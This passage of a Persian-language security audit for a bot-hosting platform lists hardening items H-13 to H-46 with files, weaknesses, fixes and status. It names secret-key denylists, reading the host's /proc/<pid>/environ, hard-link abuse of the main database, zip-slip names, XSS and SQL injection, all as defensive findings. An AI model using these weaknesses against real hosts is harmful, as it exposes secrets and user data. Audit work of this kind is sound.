- **وضعیت فعلی:** build_bot_env کل os.environ را کپی و فقط کلیدهای شامل TOKEN/SECRET/PASSWORD/API_KEY/PRIVATE/CREDENTIAL یا RAILWAY_* را حذف می‌کند.
- **ضعف یا فرصت بهبود:** هر راز آینده با نام دیگر (مثل DATABASE_URL، OPENAI_KEY، *_DSN، AWS_ACCESS_KEY_ID) بی‌صدا به ربات کاربر نشت می‌کند.
- **راهکار پیشنهادی:** فقط INFRA_ENV_KEYS/INFRA_ENV_PREFIXES (که از قبل تعریف شده‌اند) به‌علاوه‌ی متغیرهای کاربر منتقل شوند؛ denylist فعلی به‌عنوان لایه‌ی دوم بماند. (یادداشت: بدون ایزوله‌سازی سطح سیستم‌عامل، ربات هم‌کاربر ممکن است /proc/<pid>/environ میزبان را بخواند؛ این مورد با ایزوله‌سازی زیرساختی حل می‌شود.)
- **مزیت مورد انتظار:** جلوگیری از نشت اسرار جدید بدون نیاز به به‌روزرسانی فهرست.
- **وضعیت اجرا:** ✅ رفعشده

### H-14 — باز کردن دفاعی دیتابیس‌های غیرقابل‌اعتماد کاربر در پروسه‌ی میزبان

- **اولویت:** توصیهشده | **منبع:** G2-H03
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/databases.py`, `kodbot/services/hosting/db_files.py`
- **وضعیت فعلی:** _reset_sqlite_file، _count_db_tables، validate_sqlite_file و _sqlite_snapshot فایل‌های SQLite ساخته/آپلودشده‌ی کاربر را مستقیم در پروسه‌ی اصلی باز می‌کنند و DELETE/VACUUM/integrity_check اجرا می‌کنند.
- **ضعف یا فرصت بهبود:** schema مخرب (تریگر، ستون generated، view، CHECK سنگین) می‌تواند CPU/حافظه‌ی ترد پردازش آپدیت را مصرف کند (توصیه‌ی رسمی SQLite برای فایل‌های نامطمئن).
- **راهکار پیشنهادی:** پس از اتصال: `PRAGMA trusted_schema=OFF`، در Python≥3.12 `conn.setconfig(sqlite3.SQLITE_DBCONFIG_DEFENSIVE, True)`، و `conn.set_progress_handler` با بودجه‌ی زمانی برای قطع عملیات طولانی؛ integrity_check با سقف زمان یا quick_check.
- **مزیت مورد انتظار:** مقاومت در برابر فایل دیتابیس مخرب و جلوگیری از گیر کردن تردهای پردازش.
- **وضعیت اجرا:** ✅ رفعشده

### H-15 — helper مشترک و اتمیک برای claim درخواست‌های pending_requests

- **اولویت:** توصیهشده | **منبع:** G3-H04
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/requests.py`, `kodbot/handlers/hosting/deploy.py`, `kodbot/handlers/hosting/update.py`, `kodbot/handlers/libraries.py`, `kodbot/handlers/routes/admin.py`
- **وضعیت فعلی:** update.py claim اتمیک دارد ولی deploy، lib و enterprise الگوی SELECT سپس UPDATE بدون شرط دارند.
- **ضعف یا فرصت بهبود:** تکرار کد و ناسازگاری؛ هر مسیر جدید ممکن است دوباره غیراتمیک نوشته شود.
- **راهکار پیشنهادی:** تابع claim_request(req_id, type, from_status, to_status) -> row|None در یک ماژول مشترک (مثلاً db یا services) و استفاده‌ی همه‌ی مسیرهای تأیید/رد از آن.
- **مزیت مورد انتظار:** حذف ریشه‌ای تأیید/رد دوباره در همه‌ی انواع درخواست.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-16 — دروازه‌ی deny-by-default برای کل دامنه‌ی admin در جدول مسیر

- **اولویت:** توصیهشده | **منبع:** G4_routes-H01
- **فایل یا ماژول مرتبط:** `kodbot/handlers/routes/admin.py`
- **وضعیت فعلی:** مجوز در هر هندلر جداگانه چک می‌شود؛ چند شاخه‌ی inline فراموش شده‌اند (یافته‌های ۰۱ و ۰۲) و شاخه‌های admin_gift_points، admin_send_user، admin_deduct_points، admin_reply_ticket و create_discount برای غیرادمین state ادمینی می‌سازند (state جاری کاربر را هم بازنویسی می‌کنند).
- **ضعف یا فرصت بهبود:** هر شاخه‌ی جدید که is_admin را فراموش کند فوراً قابل سوءاستفاده است.
- **راهکار پیشنهادی:** در ابتدای route_callback و route_state فایل admin: اگر data/st متعلق به این دامنه است و is_admin(user_id) نادرست است، answer_callback('دسترسی ندارید') و return (برای state، NOT_HANDLED). بررسی‌های داخلی هندلرها به‌عنوان دفاع در عمق باقی بمانند. تست: برای هر callback ادمینی، کاربر عادی هیچ تغییری در DB ایجاد نکند.
- **مزیت مورد انتظار:** حذف کامل یک کلاس آسیب‌پذیری با یک تغییر کوچک و قابل آزمون.
- **وضعیت اجرا:** ✅ رفعشده

### H-17 — تابع مشترک parse امن callback_data در routes/base.py

- **اولویت:** توصیهشده | **منبع:** G4_routes-H02
- **فایل یا ماژول مرتبط:** `kodbot/handlers/routes/admin.py`, `kodbot/handlers/routes/base.py`, `kodbot/handlers/routes/commerce.py`, `kodbot/handlers/routes/community.py`, `kodbot/handlers/routes/hosting.py`, `kodbot/handlers/routes/libraries.py`, `kodbot/handlers/routes/web.py`
- **وضعیت فعلی:** ده‌ها شاخه int(data.split(':')[1]) را مستقیماً اجرا می‌کنند.
- **ضعف یا فرصت بهبود:** استثنا روی ورودی نامعتبر، عدم امکان اعمال یکنواخت قید (مثبت بودن، بازه).
- **راهکار پیشنهادی:** تابع کوچکی که تعداد بخش‌ها و نوع/مثبت بودن را چک و در خطا None برگرداند؛ شاخه‌ها در صورت None پاسخ «درخواست نامعتبر» بدهند.
- **مزیت مورد انتظار:** حذف استثناهای نویزی، و جای واحد برای اعتبارسنجی اعداد (پیشگیری از نمونه‌هایی مثل یافته‌ی ۰۳).
- **وضعیت اجرا:** ✅ رفعشده

### H-18 — سلسله‌مراتب مدیران: فقط مدیران پایه (env) بتوانند مدیر اضافه یا حذف کنند، با تأیید برای «افزودن به عنوان مدیر»

- **اولویت:** توصیهشده | **منبع:** G5-H01
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/managers.py`, `kodbot/handlers/admin/users.py`
- **وضعیت فعلی:** هر مدیر اضافه (حتی مدیری که خود با یک کلیک admin_make_manager:<id> اضافه شده) می‌تواند مدیر جدید بسازد یا دیگر مدیران اضافه را حذف کند. دکمه‌ی admin_make_manager هم بدون مرحله‌ی تأیید اجرا می‌شود.
- **ضعف یا فرصت بهبود:** یک حساب مدیر اضافه‌ی لو رفته می‌تواند حساب‌های دیگر را مدیر کند و مدیران سالم را حذف کند. یک کلیک اشتباه هم کاربر را مدیر کامل می‌کند.
- **راهکار پیشنهادی:** در handle_admin_make_manager، handle_admin_add_manager(_prompt) و handle_admin_remove_manager(_prompt) شرط `admin_id in settings.BASE_ADMIN_IDS` (پس از اصلاح G5-01) را بگذارید. برای admin_make_manager یک مرحله‌ی تأیید (admin_make_manager_ok:<id>) اضافه کنید. شناسه‌ی هدف مثبت باشد و ترجیحاً در users وجود داشته باشد. به مدیران پایه اطلاع داده شود (_notify_admins).
- **مزیت مورد انتظار:** محدود شدن آسیب حساب مدیر لو رفته و جلوگیری از ارتقای ناخواسته‌ی دسترسی.
- **وضعیت اجرا:** ✅ رفعشده

### H-19 — کمتر نشان دادن توکن پرداخت و حذف پیام توکن از چت

- **اولویت:** توصیهشده | **منبع:** G5-H02
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/finance.py`, `kodbot/handlers/routes/admin.py`
- **وضعیت فعلی:** handle_payment_token_panel ده کاراکتر اول و پنج کاراکتر آخر توکن را نشان می‌دهد و توکن‌های ≤۱۵ کاراکتر را کامل نمایش می‌دهد. پیامی که مدیر توکن جدید را در آن می‌فرستد در چت می‌ماند. ورودی هم اعتبارسنجی نمی‌شود.
- **ضعف یا فرصت بهبود:** ۱۵ کاراکتر از یک راز پرداخت برای همه‌ی مدیران اضافه، و در تاریخچه‌ی چت، افشا می‌شود. توکن خالی یا اشتباه بی‌صدا درگاه پرداخت را از کار می‌اندازد.
- **راهکار پیشنهادی:** فقط ۴ کاراکتر آخر را نشان دهید (`'…'+t[-4:]`). بعد از ذخیره، پیام مدیر را با delete_message پاک کنید. توکن خالی یا دارای فاصله را رد کنید. تغییر توکن را فقط برای مدیران پایه مجاز کنید و به بقیه‌ی مدیران اطلاع دهید.
- **مزیت مورد انتظار:** کاهش سطح افشای راز پرداخت و جلوگیری از خاموش شدن ناخواسته‌ی پرداخت.
- **وضعیت اجرا:** ✅ رفعشده

### H-20 — بررسی کانال پیش از افزودن به کانال‌های اجباری

- **اولویت:** توصیهشده | **منبع:** G5-H03
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/managers.py`
- **وضعیت فعلی:** handle_admin_add_channel هر رشته‌ای را بدون بررسی به required_channels اضافه می‌کند.
- **ضعف یا فرصت بهبود:** اگر کانال وجود نداشته باشد یا ربات در آن عضو یا ادمین نباشد، getChatMember برای همه شکست می‌خورد و verify_required_channels برای همه‌ی کاربران False می‌شود. یعنی هیچ کاربر غیرمدیری فعال نمی‌ماند (قفل کامل سرویس با یک اشتباه تایپی).
- **راهکار پیشنهادی:** قبل از ذخیره، api('getChat', {'chat_id': ch}) یا getChatMember برای خود ربات را صدا بزنید. اگر ok نبود، به مدیر هشدار بدهید و ذخیره نکنید. قالب یوزرنیم را هم بررسی کنید.
- **مزیت مورد انتظار:** جلوگیری از قطع دسترسی همه‌ی کاربران بر اثر پیکربندی اشتباه.
- **وضعیت اجرا:** ✅ رفعشده

### H-21 — مسدودسازی کاربر (به‌ویژه «کد مخرب») ربات‌های در حال اجرای او را هم متوقف کند

- **اولویت:** توصیهشده | **منبع:** G5-H04
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/users.py`
- **وضعیت فعلی:** handle_block_confirm فقط is_blocked=1 را تنظیم می‌کند. ربات‌های کاربر به اجرا ادامه می‌دهند و watchdog آن‌ها را بازراه‌اندازی می‌کند. مسدود کردن مدیر هم اثری ندارد ولی پیام «مسدود شد» داده می‌شود.
- **ضعف یا فرصت بهبود:** مسدود کردن به دلیل «تلاش برای اجرای کد مخرب» جلوی کد مخربی را که همین حالا روی سرور اجرا می‌شود نمی‌گیرد.
- **راهکار پیشنهادی:** بعد از مسدودسازی، ربات‌های running کاربر با همان سرویس توقف موجود (services/hosting/control یا lifecycle) متوقف و status='stopped' شوند تا watchdog بازراه‌اندازی نکند. مسدود کردن مدیر یا خود مدیر رد شود. reason فقط از کلیدهای reason_map پذیرفته شود.
- **مزیت مورد انتظار:** مهار واقعی کاربر متخلف و یکدستی وضعیت.
- **وضعیت اجرا:** ✅ رفعشده

### H-22 — فیلتر redaction توکن در logger و helper مشترک برای URLهای حاوی توکن

- **اولویت:** توصیهشده | **منبع:** G7-H02
- **فایل یا ماژول مرتبط:** `kodbot/bale/client.py`, `kodbot/config/settings.py`, `kodbot/core/logger.py`
- **وضعیت فعلی:** توکن در BASE_URL و URLهای فایل (staging.py، routes/community.py) به‌صورت پراکنده ساخته می‌شود.
- **ضعف یا فرصت بهبود:** هر لاگ یا پیام خطای جدیدی که str(e) را چاپ کند توکن را افشا می‌کند (G7-05/G7-06).
- **راهکار پیشنهادی:** logging.Filter که رشته‌ی توکن را با *** جایگزین کند + یک تابع file_url(path) و download_file در bale/client که خطا را بدون URL برمی‌گرداند.
- **مزیت مورد انتظار:** دفاع در عمق؛ جلوگیری از تکرار این کلاس باگ.
- **وضعیت اجرا:** ✅ رفعشده

### H-23 — کش کوتاه‌مدت عضویت کانال و حذف UPDATE در هر بررسی

- **اولویت:** توصیهشده | **منبع:** G7-H04
- **فایل یا ماژول مرتبط:** `kodbot/access/membership.py`
- **وضعیت فعلی:** هر is_active_user/check_activation برای هر کانال getChatMember (timeout ۳۰ ثانیه) می‌زند و در صورت موفقیت UPDATE users اجرا می‌کند.
- **ضعف یا فرصت بهبود:** هر اقدام gated یک یا چند round-trip شبکه + یک write دیتابیس دارد؛ در کندی بله workerها اشغال می‌شوند و قفل نوشتن بیشتر می‌شود.
- **راهکار پیشنهادی:** کش per-user (مثلاً ۶۰ ثانیه) برای نتیجه‌ی مثبت؛ UPDATE فقط وقتی channel_joined=0 است؛ timeout کوتاه‌تر برای getChatMember.
- **مزیت مورد انتظار:** کاهش تأخیر و بار DB/API در hot path.
- **وضعیت اجرا:** ✅ رفعشده

### H-24 — زمان‌بند هفتگی مقاوم و یک‌بار-اجرا

- **اولویت:** توصیهشده | **منبع:** G8-H03
- **فایل یا ماژول مرتبط:** `kodbot/services/reports.py`
- **وضعیت فعلی:** tasks/weekly.weekly_scheduler بدون try/except و بدون ثبت آخرین اجرا، هر شنبه ۹:۰۰ اجرا می‌کند.
- **ضعف یا فرصت بهبود:** یک استثنا (مثلاً database is locked) ترد را برای همیشه متوقف می‌کند؛ ری‌استارت در همان دقیقه جوایز/کدهای تخفیف را دوباره می‌دهد.
- **راهکار پیشنهادی:** ذخیره‌ی تاریخ آخرین اجرا در admin_settings و بررسی آن قبل از announce_weekly_winners؛ try/except با log.exception دور هر دور حلقه.
- **مزیت مورد انتظار:** عدم توقف بی‌صدا و جلوگیری از جایزه‌ی تکراری.
- **وضعیت اجرا:** ✅ رفعشده

### H-25 — ارسال همگانی در پس‌زمینه با گزارش پیشرفت

- **اولویت:** توصیهشده | **منبع:** G8-H05
- **فایل یا ماژول مرتبط:** `kodbot/services/broadcast.py`
- **وضعیت فعلی:** _broadcast_to_all_users در ترد پردازش آپدیت و همزمان اجرا می‌شود و مدیر تا پایان پاسخی نمی‌گیرد.
- **ضعف یا فرصت بهبود:** اشغال طولانی یکی از ۱۶ ترد و امکان اجرای موازی چند همگانی با دابل‌کلیک.
- **راهکار پیشنهادی:** اجرای یک همگانی در هر لحظه (Lock سراسری) در ترد پس‌زمینه با پیام شروع/پایان به مدیر.
- **مزیت مورد انتظار:** پاسخ‌گویی بهتر ربات و جلوگیری از همگانی تکراری.
- **وضعیت اجرا:** ✅ رفعشده

### H-26 — محدودیت نرخ برای عملیاتی که به همه‌ی ادمین‌ها پیام می‌دهند

- **اولویت:** اختیاری | **منبع:** G4_routes-H04
- **فایل یا ماژول مرتبط:** `kodbot/handlers/libraries.py`, `kodbot/handlers/routes/community.py`
- **وضعیت فعلی:** ثبت تیکت، درخواست Enterprise، ارسال کد چالش و درخواست کتابخانه هیچ محدودیتی ندارند و هر کدام به همه‌ی ADMIN_IDS پیام/فایل می‌فرستند.
- **ضعف یا فرصت بهبود:** اسپم ادمین‌ها و مصرف سهمیه‌ی API بله توسط یک کاربر.
- **راهکار پیشنهادی:** شمارش ساده در DB (مثلاً حداکثر N تیکت باز یا N درخواست در ساعت برای هر کاربر) در همان شاخه‌ها.
- **مزیت مورد انتظار:** مقاومت در برابر سوءاستفاده‌ی ارزان و حفظ کارایی پشتیبانی.
- **وضعیت اجرا:** ✅ رفعشده

### H-27 — escape کامل HTML لاگ

- **اولویت:** اختیاری | **منبع:** G1-H04
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/logs.py`
- **وضعیت فعلی:** generate_html_log فقط < و > را در msg جایگزین می‌کند؛ bot_name، ts و level escape نمی‌شوند.
- **ضعف یا فرصت بهبود:** امروز bot_name با regex محدود است، ولی هر تغییر آینده در منبع نام یا سطح، XSS در فایل HTML باز‌شده توسط ادمین ایجاد می‌کند؛ & هم نمایش را خراب می‌کند.
- **راهکار پیشنهادی:** استفاده از html.escape برای همه‌ی مقادیر درج‌شده.
- **مزیت مورد انتظار:** مقاومت در برابر ورودی مخرب بدون هزینه.
- **وضعیت اجرا:** ✅ رفعشده

### H-28 — عدم نمایش متن خام استثنا به کاربر

- **اولویت:** اختیاری | **منبع:** G1-H05
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/process.py`
- **وضعیت فعلی:** در except شروع ربات str(e)[:100] برای کاربر ارسال می‌شود.
- **ضعف یا فرصت بهبود:** مسیرهای داخلی سرور و جزئیات پیاده‌سازی افشا می‌شود.
- **راهکار پیشنهادی:** ارسال type(e).__name__ و پیام عمومی؛ جزئیات فقط در لاگ سرور.
- **مزیت مورد انتظار:** کاهش افشای اطلاعات داخلی.
- **وضعیت اجرا:** ✅ رفعشده

### H-29 — فهرست مجاز ستون‌ها در _set_bot_fields

- **اولویت:** اختیاری | **منبع:** G1-H06
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/control.py`
- **وضعیت فعلی:** نام ستون‌ها از کلیدهای kwargs مستقیماً در SQL با f-string درج می‌شود؛ همه‌ی فراخواننده‌ها فعلاً literal هستند.
- **ضعف یا فرصت بهبود:** هر فراخوانی آینده با کلید پویا به تزریق SQL منجر می‌شود.
- **راهکار پیشنهادی:** مجموعه‌ی ثابت ستون‌های مجاز (status, pid, approved_by, ...) و رد کلید ناشناخته با ValueError.
- **مزیت مورد انتظار:** حذف یک مسیر بالقوه‌ی تزریق با تغییر کوچک.
- **وضعیت اجرا:** ✅ رفعشده

### H-30 — کاهش زمان نگه‌داشتن قفل ربات در watchdog هنگام قطعی بله

- **اولویت:** اختیاری | **منبع:** G1-H07
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/process.py`, `kodbot/tasks/watchdog.py`
- **وضعیت فعلی:** watchdog زیر قفل عملیات ربات start_bot_process (که send_message با timeout=30 دارد) و send_message را صدا می‌زند و ربات‌ها را ترتیبی پردازش می‌کند.
- **ضعف یا فرصت بهبود:** در قطعی API بله هر ری‌استارت تا ده‌ها ثانیه قفل را نگه می‌دارد و کل چرخه‌ی watchdog برای همه‌ی ربات‌ها کند می‌شود؛ کاربر در این مدت پیام BUSY می‌گیرد.
- **راهکار پیشنهادی:** ارسال اعلان‌ها پس از آزاد کردن قفل (یا در thread جدا)؛ حلقه‌ی پایش مستقل از تأخیر شبکه.
- **مزیت مورد انتظار:** پایداری watchdog در قطعی سرویس خارجی.
- **وضعیت اجرا:** ✅ رفعشده

### H-31 — رد hard link و فایل‌های خارج از پوشه در عملیات دیتابیس

- **اولویت:** اختیاری | **منبع:** G2-H04
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/db_files.py`
- **وضعیت فعلی:** find_db_files فقط symlink را رد می‌کند.
- **ضعف یا فرصت بهبود:** ربات کاربر (هم‌uid) می‌تواند hard link به kodbot.db بسازد؛ سپس export/reset/delete میزبان روی دیتابیس اصلی اجرا می‌شود (confused deputy). امروز چون ربات خودش بدون ایزوله اجرا می‌شود ارزش افزوده کم است، اما با افزودن ایزوله‌سازی حیاتی می‌شود.
- **راهکار پیشنهادی:** در find_db_files فایل‌هایی با st_nlink>1 یا (st_dev, st_ino) برابر DB_PATH رد شوند.
- **مزیت مورد انتظار:** جلوگیری از سوءاستفاده‌ی آینده از عملیات دیتابیس میزبان.
- **وضعیت اجرا:** ✅ رفعشده

### H-32 — چک حجم کل پیش از snapshot در db_export_service

- **اولویت:** اختیاری | **منبع:** G2-H05
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/databases.py`
- **وضعیت فعلی:** همه‌ی فایل‌های هدف ابتدا در TMP_EXPORT_DIR snapshot و zip می‌شوند و فقط بعد از آن حجم با سقف آپلود بله مقایسه می‌شود.
- **ضعف یا فرصت بهبود:** دیتابیس‌های بسیار بزرگ ابتدا Volume را پر می‌کنند و بعد رد می‌شوند.
- **راهکار پیشنهادی:** مجموع st_size فایل‌ها پیش از snapshot با یک سقف معقول (مثلاً چند برابر BALE_UPLOAD_LIMIT_MB) مقایسه و در صورت عبور زودتر خطا داده شود.
- **مزیت مورد انتظار:** جلوگیری از مصرف بی‌فایده‌ی دیسک و زمان.
- **وضعیت اجرا:** ✅ رفعشده

### H-33 — تراکنش اتمیک و UPSERT در set_bot_env_vars

- **اولویت:** اختیاری | **منبع:** G2-H06
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/env_vars.py`
- **وضعیت فعلی:** شمارش متغیرهای موجود با SELECT بیرون از تراکنش نوشتنی و سپس INSERT/UPDATE جداگانه.
- **ضعف یا فرصت بهبود:** درخواست‌های همزمان می‌توانند سقف MAX_ENV_VARS_PER_BOT را رد کنند یا با IntegrityError روی PRIMARY KEY شکست بخورند (در آزمون همزمانی بازتولید نشد).
- **راهکار پیشنهادی:** شروع با `BEGIN IMMEDIATE` و استفاده از `INSERT ... ON CONFLICT(bot_id,key) DO UPDATE`.
- **مزیت مورد انتظار:** سهمیه‌ی قطعی و حذف شکست‌های همزمانی.
- **وضعیت اجرا:** ✅ رفعشده

### H-34 — مهلت کلی برای دانلود فایل از بله

- **اولویت:** اختیاری | **منبع:** G2-H07
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/staging.py`
- **وضعیت فعلی:** download_bale_file timeout=(10,60) دارد که برای هر read است، نه کل دانلود.
- **ضعف یا فرصت بهبود:** اتصال کند ولی پیوسته می‌تواند ترد پردازش آپدیت را برای مدت نامحدود (تا سقف حجم) مشغول کند.
- **راهکار پیشنهادی:** در حلقه‌ی iter_content مهلت کل (مثلاً ۱۸۰ ثانیه) چک شود و با خطای کاربرپسند پایان یابد.
- **مزیت مورد انتظار:** کران‌دار شدن زمان اشغال ترد در قطعی/کندی شبکه.
- **وضعیت اجرا:** ✅ رفعشده

### H-35 — حذف thread مستقل threading.Timer برای هر نمایش مقدار متغیر

- **اولویت:** اختیاری | **منبع:** G3-H03
- **فایل یا ماژول مرتبط:** `kodbot/handlers/hosting/env.py`
- **وضعیت فعلی:** هر کلیک bot_env_show یک Timer (یک thread سیستم‌عامل) ۳۰ ثانیه‌ای می‌سازد.
- **ضعف یا فرصت بهبود:** کلیک‌های پشت‌سرهم می‌تواند تعداد زیادی thread هم‌زمان بسازد.
- **راهکار پیشنهادی:** یک thread/صف واحد با heap زمان‌بندی حذف پیام‌ها (یا محدودیت نرخ per-user برای show).
- **مزیت مورد انتظار:** جلوگیری از رشد بی‌حد threadها.
- **وضعیت اجرا:** ✅ رفعشده

### H-36 — استفاده از secrets برای کلید کتابخانه‌ی اختصاصی

- **اولویت:** اختیاری | **منبع:** G4_routes-H05
- **فایل یا ماژول مرتبط:** `kodbot/handlers/routes/libraries.py`
- **وضعیت فعلی:** lib_key با random.choices (غیررمزنگارانه) ساخته می‌شود (L85) و نقش کلید اشتراک mappingها را دارد.
- **ضعف یا فرصت بهبود:** پیش‌بینی‌پذیری نظری کلید.
- **راهکار پیشنهادی:** secrets.choice برای lib_key (قالب KEY-XXXX حفظ شود).
- **مزیت مورد انتظار:** کلید غیرقابل‌حدس بدون وابستگی جدید.
- **وضعیت اجرا:** ✅ رفعشده

### H-37 — سقف طول/تعداد برای ورودی‌های آزاد ذخیره‌شونده

- **اولویت:** اختیاری | **منبع:** G4_routes-H06
- **فایل یا ماژول مرتبط:** `kodbot/handlers/routes/community.py`, `kodbot/handlers/routes/libraries.py`, `kodbot/handlers/routes/web.py`
- **وضعیت فعلی:** نام کتابخانه‌ی اختصاصی، تعداد mappingها، نام پروژه/گروه وب (با وجود پیام «۲ تا ۳۰ کاراکتر»)، موضوع تیکت و نام شرکت بدون سقف ذخیره می‌شوند؛ موضوع/متن تیکت خالی (پیام عکس) هم پذیرفته می‌شود.
- **ضعف یا فرصت بهبود:** رشد بی‌رویه‌ی DB/state و ناسازگاری با متن راهنما.
- **راهکار پیشنهادی:** اعمال حداقل/حداکثر طول اعلام‌شده و سقف تعداد mapping (مثلاً ۲۰۰) با پیام خطا در همان state.
- **مزیت مورد انتظار:** داده‌ی سالم‌تر و جلوگیری از سوءاستفاده‌ی حافظه/دیسک.
- **وضعیت اجرا:** ✅ رفعشده

### H-38 — پاک‌سازی داده‌ی کاربر در لاگ «Unhandled callback»

- **اولویت:** اختیاری | **منبع:** G4_routes-H08
- **فایل یا ماژول مرتبط:** `kodbot/handlers/router.py`
- **وضعیت فعلی:** L73: log.warning(f'Unhandled callback: {data}') رشته‌ی کامل مهاجم (شامل newline) را لاگ می‌کند.
- **ضعف یا فرصت بهبود:** تزریق خطوط جعلی در لاگ.
- **راهکار پیشنهادی:** لاگ با repr(data[:64]) و شناسه‌ی کاربر.
- **مزیت مورد انتظار:** لاگ قابل اعتماد برای پایش.
- **وضعیت اجرا:** ✅ رفعشده

### H-39 — داشبورد آمار با سه کوئری GROUP BY به‌جای ۴۲ کوئری

- **اولویت:** اختیاری | **منبع:** G5-H08
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/stats.py`
- **وضعیت فعلی:** handle_stats_dashboard برای هر روز از ۱۴ روز سه کوئری بازه‌ای جدا روی users، payments و deployed_bots اجرا می‌کند (۴۲ اسکن، بدون ایندکس تاریخ).
- **ضعف یا فرصت بهبود:** روی جدول‌های بزرگ کند است و worker را مشغول نگه می‌دارد.
- **راهکار پیشنهادی:** برای هر جدول یک `SELECT substr(col,1,10) d, COUNT(*)/SUM(amount) ... WHERE col>=? GROUP BY d` اجرا کنید و در پایتون روی ۱۴ روز نگاشت کنید.
- **مزیت مورد انتظار:** کاهش بار DB با همان خروجی.
- **وضعیت اجرا:** ✅ رفعشده

### H-40 — مرحله‌ی تأیید و پیام شفاف برای حذف کتابخانه

- **اولویت:** اختیاری | **منبع:** G5-H09
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/libraries.py`
- **وضعیت فعلی:** admin_delete_library:<id> بدون تأیید و بدون بررسی وجود رکورد، ردیف library_installs را حذف می‌کند و می‌گوید «کتابخانه حذف شد»، ولی بسته روی مفسر مشترک نصب می‌ماند (که عمداً درست است، چون حذف سراسری ربات‌های دیگر را می‌شکند).
- **ضعف یا فرصت بهبود:** پیام گمراه‌کننده است و یک کلیک اشتباه سهمیه‌ی کاربر را تغییر می‌دهد.
- **راهکار پیشنهادی:** یک مرحله‌ی تأیید اضافه کنید، rowcount را بررسی کنید و پیام را به «رکورد کتابخانه حذف شد (بسته‌ی مشترک حذف نمی‌شود)» تغییر دهید.
- **مزیت مورد انتظار:** جلوگیری از خطای انسانی و شفافیت رفتار.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-41 — تأیید/رد atomic درخواست scrape و بازبینی

- **اولویت:** اختیاری | **منبع:** G6-H04
- **فایل یا ماژول مرتبط:** `kodbot/handlers/routes/web.py`, `kodbot/handlers/web/tools.py`
- **وضعیت فعلی:** handle_scrape_approve وضعیت pending را می‌خواند، فایل را ارسال می‌کند و بعد به done تغییر می‌دهد.
- **ضعف یا فرصت بهبود:** دو مدیر هم‌زمان (یا دو کلیک) هر دو از بررسی عبور کرده و فایل را دوبار می‌فرستند.
- **راهکار پیشنهادی:** ابتدا `UPDATE scrape_requests SET status='processing' WHERE id=? AND status='pending'` و ادامه فقط اگر rowcount=1.
- **مزیت مورد انتظار:** حذف پردازش تکراری در عملیات مدیریتی.
- **وضعیت اجرا:** ✅ رفعشده

### H-42 — ارسال دانلودهای پروژه‌ی وب از حافظه به‌جای فایل موقت در LOGS_DIR

- **اولویت:** اختیاری | **منبع:** G6-H05
- **فایل یا ماژول مرتبط:** `kodbot/handlers/web/projects.py`
- **وضعیت فعلی:** handle_web_download_zip/html ابتدا BytesIO را روی دیسک (bot_logs) می‌نویسند، دوباره می‌خوانند و با except: bare حذف می‌کنند.
- **ضعف یا فرصت بهبود:** I/O اضافی روی Volume، باقی ماندن فایل در صورت استثنا، bare except.
- **راهکار پیشنهادی:** ارسال مستقیم ('index.zip', buf) در files و حذف فایل موقت؛ جایگزینی except: با except OSError در صورت نیاز.
- **مزیت مورد انتظار:** کد ساده‌تر و بدون نشت فایل.
- **وضعیت اجرا:** ✅ رفعشده

### H-43 — پاک‌سازی نام فایل‌های داخل ZIP خروجی scraper

- **اولویت:** اختیاری | **منبع:** G6-H06
- **فایل یا ماژول مرتبط:** `kodbot/services/web_scrape.py`
- **وضعیت فعلی:** نام entry از path آدرس asset با replace('/', '_') ساخته می‌شود.
- **ضعف یا فرصت بهبود:** مسیرهایی مانند '/..' یا حاوی '\\' نام‌هایی مثل '..' یا '..\\x' تولید می‌کنند که در برخی ابزارهای استخراج ویندوز به zip-slip روی سیستم کاربر منجر می‌شود.
- **راهکار پیشنهادی:** فقط [A-Za-z0-9._-] نگه دارید، '..' و نام‌های خالی را جایگزین و طول را محدود کنید.
- **مزیت مورد انتظار:** خروجی امن برای کاربر نهایی.
- **وضعیت اجرا:** ✅ رفعشده

### H-44 — نسخه‌گیری پیش از جایگزینی کامل کد پروژه

- **اولویت:** اختیاری | **منبع:** G6-H07
- **فایل یا ماژول مرتبط:** `kodbot/handlers/routes/web.py`, `kodbot/handlers/web/helpers.py`
- **وضعیت فعلی:** جدول web_project_versions وجود دارد ولی استفاده نمی‌شود؛ جایگزینی کد خام نسخه‌ی قبلی را از بین می‌برد.
- **ضعف یا فرصت بهبود:** هر اشتباه کاربر (یا G6-19) بدون امکان بازگردانی است.
- **راهکار پیشنهادی:** درج نسخه‌ی فعلی در web_project_versions پیش از هر جایگزینی (با سقف چند نسخه‌ی آخر).
- **مزیت مورد انتظار:** امکان بازیابی داده‌ی کاربر با هزینه‌ی کم.
- **وضعیت اجرا:** ✅ رفعشده

### H-45 — پرهیز از f-string در نام ستون و تجمیع نگاشت آیتم‌ها

- **اولویت:** اختیاری | **منبع:** G6-H08
- **فایل یا ماژول مرتبط:** `kodbot/config/plans.py`, `kodbot/handlers/commerce/shop.py`
- **وضعیت فعلی:** ستون هدف با f-string از field_map ثابت ساخته می‌شود و field_map/amount_map جدا از SHOP_ITEMS نگه داشته شده‌اند.
- **ضعف یا فرصت بهبود:** امن است فقط تا وقتی که field_map ثابت بماند؛ افزودن آیتم در SHOP_ITEMS بدون به‌روزرسانی map باعث کسر امتیاز بدون اثر می‌شود.
- **راهکار پیشنهادی:** انتقال column و amount به خود SHOP_ITEMS و بررسی وجودشان پیش از spend_points؛ کسر امتیاز و UPDATE ستون در یک تراکنش.
- **مزیت مورد انتظار:** جلوگیری از کسر امتیاز بدون تحویل و حذف الگوی خطرناک SQL پویا.
- **وضعیت اجرا:** ✅ رفعشده

### H-46 — کش فهرست مدیران

- **اولویت:** اختیاری | **منبع:** G7-H05
- **فایل یا ماژول مرتبط:** `kodbot/access/admins.py`
